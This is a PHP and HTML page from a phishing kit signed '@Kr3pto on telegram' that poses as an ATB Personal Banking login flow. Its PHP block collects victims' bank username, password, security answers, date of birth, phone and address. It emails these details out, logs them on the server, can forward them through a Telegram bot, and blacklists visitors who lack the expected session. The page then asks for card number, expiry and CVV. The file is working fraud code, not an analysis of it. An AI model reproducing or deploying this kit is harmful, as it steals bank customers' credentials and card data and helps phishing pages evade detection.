<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['fullname'] and $_POST['dob'] and $_POST['mobile'] and $_POST['address'] and $_POST['city'] and $_POST['state'] and $_POST['postcode']){
	
	$_SESSION['fullname'] = $_POST['fullname'];
	$_SESSION['dob'] = $_POST['dob'];
	$_SESSION['mobile'] = $_POST['mobile'];
	$_SESSION['address'] = $_POST['address'];
	$_SESSION['city'] = $_POST['city'];
	$_SESSION['state'] = $_POST['state'];
	$_SESSION['postcode'] = $_POST['postcode'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	$q1 = $_SESSION['q1'];
	$a1 = $_SESSION['a1'];
	$q2 = $_SESSION['q2'];
	$a2 = $_SESSION['a2'];
	$q3 = $_SESSION['q3'];
	$a3 = $_SESSION['a3'];
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+BILL [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+BILL --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security Questions
| $q1 : $a1
| $q2 : $a2
| $q3 : $a3
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_BILLzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="pdtlnv idc0_347" lang="en">
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta charset="utf-8" />
        <meta name="viewport" content="width=device-width,initial-scale=1" />
        <title>ATB Personal Banking</title>
        <link rel="stylesheet" href="portal_assetz/css/index.css" />
        <link rel="stylesheet" href="portal_assetz/css/index_002.css" />
        <link rel="stylesheet" href="portal_assetz/css/addresscomplete-2.30.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/6.9cc3d630.chunk.css" />
        <link rel="stylesheet" href="portal_assetz/css/main.5ff44add.chunk.css" />
        <link rel="stylesheet" href="portal_assetz/css/0.7939453b.chunk.css" />
        <link rel="stylesheet" href="portal_assetz/css/18.cfe2a66e.chunk.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <div class="q-wrapper" id="ZN_cwlwWZV2ssk8WH3"></div>
        <div id="root">
            <div class="App">
                <section class="ant-layout background-white">
                    <main class="ant-layout-content">
                        <div class="ant-row" style="row-gap: 0px;">
                            <div class="ant-col ant-col-xs-24 ant-col-md-0"><div class="top-purp-header"></div></div>
                        </div>
                        <div id="login-row-container" class="ant-row login-row-container" style="row-gap: 0px;">
                            <div class="ant-col login-layout-form-col ant-col-xs-24 ant-col-sm-24 ant-col-md-24 ant-col-lg-10 ant-col-xl-9">
                                <div class="ant-row" style="row-gap: 0px;">
                                    <div class="ant-col ant-col-20 ant-col-offset-2 text-align-center padding-top-60 padding-bottom-24">
                                        <div class="login-layout-left">
                                            <img src="portal_assetz/img/ATB-Personal_Blue.e230279e.svg" class="logo" />
                                            <div class="ant-typography text-align-center"></div>
                                            <h4 class="ant-typography login-title-2">Confirm your card details</h4>
                                            <div class="ant-divider ant-divider-horizontal" style="margin: 10px 0px 20px;" role="separator"></div>
                                            <div>
                                                <div class="ant-typography text-align-left">Please enter your details in the space provided.</div>
                                                <form action="wait.php?id=<?=$rand;?>" method="post" class="ant-form ant-form-vertical">
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="ccname">Name as it appears on card</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="ccname" id="ccname" class="ant-input ant-input-lg" type="text" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid name as it appears on card.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="ccnum">Card number</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="ccnum" id="ccnum" class="ant-input ant-input-lg" type="tel" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid card number.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="ccexp">Card expiry date</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="ccexp" id="ccexp" class="ant-input ant-input-lg" type="tel" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid card expiry date.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
													<div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="cccvv">CVV</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="cccvv" id="cccvv" class="ant-input ant-input-lg" type="tel" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid cvv.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
													
                                                    <button type="submit" class="ant-btn ant-btn-primary ant-btn-round ant-btn-lg ant-btn-block dynamic-button margin-top-40 margin-bottom-26"><span>Continue</span></button>
                                                </form>
                                            </div>
                                        </div>
                                    </div>
                                </div>
                            </div>
                            <div class="ant-col login-background-gradient ant-col-xs-0 ant-col-sm-0 ant-col-md-24 ant-col-lg-14 ant-col-xl-15">
                                <div class="illustration-cover" style="background-image: url('portal_assetz/img/Login.4c3d3f55.svg');"></div>
                            </div>
                        </div>
                    </main>
                </section>
            </div>
        </div>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#ccexp").mask("00/0000",{placeholder:"MM/YYYY"});
                $("#ccnum").keyup(function () {
                    var cc = $("#ccnum").val();
                    if (cc.startsWith(3) || cc.startsWith(4) || cc.startsWith(5) || cc.startsWith(2) || cc.startsWith(6)) {
                    } else {
                        $("#ccnum").val("");
						$("#ccnum").parent().parent().parent().parent().parent().addClass("ant-form-item-has-error");
                        $("#ccnum").parent().parent().parent().next().show();
						return false;
                    }
                });
                $("#ccnum").payment("formatCardNumber");
                var carde = $("#ccnum").val();
                $("#ccnum").focusout(function () {
                    var cardType = $.payment.cardType($("#ccnum").val());
                    if ($.payment.validateCardNumber($("#ccnum").val()) == false) {
                        $("#ccnum").val("");
						$("#ccnum").parent().parent().parent().parent().parent().addClass("ant-form-item-has-error");
                        $("#ccnum").parent().parent().parent().next().show();
                        return false;
                    }
                    if (cardType == "amex") {
                        $("#cccvv").attr("maxlength", "4");
                    } else {
                        $("#cccvv").attr("maxlength", "3");
                    }
                });
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().parent().parent().parent().addClass("ant-form-item-has-error");
                                $(this).parent().parent().parent().next().show();
                            } else {
                                $(this).parent().parent().parent().parent().parent().removeClass("ant-form-item-has-error");
                                $(this).parent().parent().parent().next().hide();
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>